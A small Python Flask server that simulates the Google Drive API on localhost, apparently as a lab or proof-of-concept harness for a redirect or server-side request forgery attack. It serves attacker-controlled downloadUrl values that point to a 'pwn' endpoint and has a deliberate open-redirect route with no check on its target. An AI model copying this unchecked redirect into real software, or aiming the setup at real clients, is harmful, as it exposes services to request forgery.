from flask import Flask, request, Response, redirect
import json

app = Flask(__name__)

# Simulated Google Drive API
@app.route('/drive/v2/files/<path:file_id>')
def drive_file(file_id):
    # If alt=media is provided, return the *file content* (attacker-controlled)
    if request.args.get('alt') == 'media':
        # return attacker-controlled JSON as file content for 'payload.txt'
        if file_id.startswith('payload'):
            # note: content-type text/plain to mimic file contents
            return '{"downloadUrl":"http://localhost:7000/pwn"}', 200, {'Content-Type': 'text/plain'}
        # otherwise return some dummy binary/content
        return 'BINARY_DATA', 200, {'Content-Type': 'application/octet-stream'}

    # Otherwise return metadata JSON (normal Drive API response)
    # special-case: a file that points to a googleapis-style open-redirect
    if file_id == 'redirect_file':
        return json.dumps({'downloadUrl': 'http://localhost:5001/drive/redirect?to=http://localhost:7000/pwn'}), 200, {'Content-Type': 'application/json'}

    return json.dumps({'downloadUrl': 'http://localhost:5002/static/image.png'}), 200, {'Content-Type': 'application/json'}


@app.route('/drive/redirect')
def redirector():
    # simple open-redirect simulation (returns 302 to `to` param)
    target = request.args.get('to') or '/'
    return redirect(target, code=302)


if __name__ == '__main__':
    app.run(port=5001, host='0.0.0.0')
